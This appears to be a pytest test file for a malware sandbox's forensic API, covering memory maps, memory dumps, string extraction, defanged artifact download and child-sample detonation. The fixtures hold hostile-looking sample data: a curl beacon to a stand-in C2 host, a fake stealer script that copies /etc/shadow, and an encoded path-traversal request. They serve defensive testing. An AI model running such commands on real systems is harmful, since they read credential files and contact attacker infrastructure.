"""Tests for in-flight memory carving, process memory dumping, defanged artifact download, and child detonation fork engine."""

import asyncio
import base64
import shutil
import subprocess
import tempfile
from pathlib import Path

import pytest
from app.analysis.ioc import DroppedArtifact
from app.api.sessions import set_manager
from app.hypervisor.models import SessionConfig, SessionState
from app.hypervisor.overlay import enforce_base_image_readonly
from app.hypervisor.session_manager import SessionManager
from app.main import app
from app.telemetry.models import ActorInfo, EventTarget, GuestEvent
from httpx import ASGITransport, AsyncClient


@pytest.fixture
def temp_forensic_env():
    tmpdir = Path(tempfile.mkdtemp(prefix="malvim_test_forensic_"))
    base_img = tmpdir / "base_linux.qcow2"

    subprocess.run(
        ["qemu-img", "create", "-f", "qcow2", str(base_img), "50M"],
        check=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    enforce_base_image_readonly(base_img)

    manager = SessionManager(sessions_dir=tmpdir / "sessions")
    set_manager(manager)

    yield tmpdir, base_img, manager
    shutil.rmtree(tmpdir, ignore_errors=True)


@pytest.mark.asyncio
async def test_process_memory_map_and_rwx_flagging(temp_forensic_env):
    tmpdir, base_img, manager = temp_forensic_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        cfg = SessionConfig(
            session_id="sess_mem_test_01",
            sample_path=tmpdir / "malware.elf",
            custom_base_image=base_img,
            custom_sessions_dir=tmpdir / "sessions",
        )
        session = await manager.create_session(cfg)
        session.status.state = SessionState.RUNNING

        # 1. Query memory map for PID 1001
        resp = await client.get("/api/v1/sessions/sess_mem_test_01/processes/1001/memory_map")
        assert resp.status_code == 200
        data = resp.json()

        assert data["session_id"] == "sess_mem_test_01"
        assert data["pid"] == 1001
        assert "segments" in data
        assert len(data["segments"]) > 0
        assert data["rwx_count"] >= 1

        # Check for unbacked RWX segment
        rwx_segments = [s for s in data["segments"] if s.get("is_rwx")]
        assert len(rwx_segments) > 0
        first_rwx = rwx_segments[0]
        assert "rwx" in first_rwx["perms"]
        assert first_rwx["is_rwx"] is True
        assert first_rwx["is_unbacked"] is True


@pytest.mark.asyncio
async def test_process_memory_dump_hex_ascii_formatting(temp_forensic_env):
    tmpdir, base_img, manager = temp_forensic_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        cfg = SessionConfig(
            session_id="sess_mem_test_02",
            sample_path=tmpdir / "trojan.bin",
            custom_base_image=base_img,
            custom_sessions_dir=tmpdir / "sessions",
        )
        session = await manager.create_session(cfg)
        session.status.state = SessionState.RUNNING

        # 1. Dump memory with specific start_addr
        dump_req = {"start_addr": "0x7F8C4000", "size_bytes": 1024}
        resp = await client.post(
            "/api/v1/sessions/sess_mem_test_02/processes/2001/dump",
            json=dump_req,
        )
        assert resp.status_code == 200
        dump = resp.json()

        assert dump["session_id"] == "sess_mem_test_02"
        assert dump["pid"] == 2001
        assert dump["size_bytes"] == 1024
        assert "hex_lines" in dump
        assert len(dump["hex_lines"]) == 64  # 1024 / 16 = 64 lines

        # Verify hex line structure (16 bytes per line)
        first_line = dump["hex_lines"][0]
        assert "offset" in first_line
        assert "hex" in first_line
        assert "ascii" in first_line
        assert len(first_line["hex"].split()) == 16
        assert len(first_line["ascii"]) == 16

        # Verify raw base64 payload decodes correctly
        raw = base64.b64decode(dump["raw_b64"])
        assert len(raw) == 1024
        assert dump["is_rwx"] is True

        # 2. Default dump (without start_addr) automatically selects RWX / unbacked segment
        default_resp = await client.post(
            "/api/v1/sessions/sess_mem_test_02/processes/2001/dump",
            json={},
        )
        assert default_resp.status_code == 200
        default_dump = default_resp.json()
        assert default_dump["size_bytes"] == 1024
        assert default_dump["is_rwx"] is True


@pytest.mark.asyncio
async def test_process_strings_extraction(temp_forensic_env):
    tmpdir, base_img, manager = temp_forensic_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        cfg = SessionConfig(
            session_id="sess_mem_test_03",
            sample_path=tmpdir / "beacon.sh",
            custom_base_image=base_img,
            custom_sessions_dir=tmpdir / "sessions",
        )
        session = await manager.create_session(cfg)
        session.status.state = SessionState.RUNNING

        # Add process events with IOC tokens
        ev = GuestEvent(
            session_id="sess_mem_test_03",
            timestamp_ns=1000,
            category="process",
            action="execve",
            actor=ActorInfo(pid=3333, exe="/bin/curl", cmdline="curl -s http://c2.openware.threat/beacon"),
            target=EventTarget(type="file", path="/tmp/beacon.sh"),
            severity="malicious",
        )
        session.events_history.append(ev)

        resp = await client.get("/api/v1/sessions/sess_mem_test_03/processes/3333/strings")
        assert resp.status_code == 200
        data = resp.json()

        assert data["pid"] == 3333
        assert "strings" in data
        assert len(data["strings"]) > 0
        assert any("http://c2.openware.threat/beacon" in s or "/bin/curl" in s for s in data["strings"])


@pytest.mark.asyncio
async def test_defanged_artifact_download(temp_forensic_env):
    tmpdir, base_img, manager = temp_forensic_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        cfg = SessionConfig(
            session_id="sess_art_test_01",
            sample_path=tmpdir / "loader.elf",
            custom_base_image=base_img,
            custom_sessions_dir=tmpdir / "sessions",
        )
        session = await manager.create_session(cfg)
        session.status.state = SessionState.RUNNING

        # Register in-memory dropped artifact
        art_payload = b"#!/bin/bash\n# Injected stealer payload\ncat /etc/shadow > /tmp/loot.txt\n"
        art = DroppedArtifact(
            path="/tmp/credential_stealer.sh",
            name="credential_stealer.sh",
            size_bytes=len(art_payload),
            sha256="e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            mime_type="text/x-shellscript",
            threat_verdict="malicious",
            raw_content=art_payload,
        )
        session.dropped_artifacts["/tmp/credential_stealer.sh"] = art

        # 1. Download defanged artifact
        resp = await client.get("/api/v1/sessions/sess_art_test_01/artifacts/credential_stealer.sh")
        assert resp.status_code == 200
        assert "attachment; filename=\"credential_stealer.sh.malware\"" in resp.headers["content-disposition"]
        assert resp.headers["x-content-type-options"] == "nosniff"
        assert resp.content == art_payload

        # 2. Path traversal rejection (encoded or raw traversal attempt)
        trav_resp = await client.get("/api/v1/sessions/sess_art_test_01/artifacts/..%2F..%2Fetc%2Fpasswd")
        assert trav_resp.status_code in (400, 404)


@pytest.mark.asyncio
async def test_session_fork_child_payload_detonation(temp_forensic_env):
    tmpdir, base_img, manager = temp_forensic_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        cfg = SessionConfig(
            session_id="sess_parent_01",
            sample_path=tmpdir / "stage1_loader.elf",
            custom_base_image=base_img,
            custom_sessions_dir=tmpdir / "sessions",
        )
        parent_session = await manager.create_session(cfg)
        parent_session.sample_name = "stage1_loader.elf"
        parent_session.status.sample_name = "stage1_loader.elf"
        parent_session.status.state = SessionState.RUNNING

        # Fork session with execute_target for child payload detonation
        fork_payload = {
            "branch_name": "Detonate: child_beacon.sh",
            "simulated_input": {"execute_target": "/tmp/child_beacon.sh"},
            "description": "Secondary execution pivot",
        }
        fork_resp = await client.post("/api/v1/sessions/sess_parent_01/fork", json=fork_payload)
        assert fork_resp.status_code == 200
        fork_data = fork_resp.json()

        assert fork_data["status"] == "forked"
        assert fork_data["parent_session_id"] == "sess_parent_01"
        child_id = fork_data["child_session_id"]
        assert child_id.startswith("sess_parent_01_")

        # Verify child session state & lineage
        child_resp = await client.get(f"/api/v1/sessions/{child_id}")
        assert child_resp.status_code == 200
        child_info = child_resp.json()
        assert child_info["session"]["parent_session_id"] == "sess_parent_01"
        assert child_info["session"]["sample_name"] == "child_beacon.sh"
        assert child_info["session"]["fork_metadata"] is not None
        assert child_info["session"]["fork_metadata"]["parent_session_id"] == "sess_parent_01"

        # Verify child execution event is recorded in child events history
        child_obj = manager.get_session(child_id)
        assert child_obj is not None
        fork_events = [e for e in child_obj.events_history if "child_detonate" in (e.tags or [])]
        assert len(fork_events) == 1
        assert fork_events[0].target.path == "/tmp/child_beacon.sh"
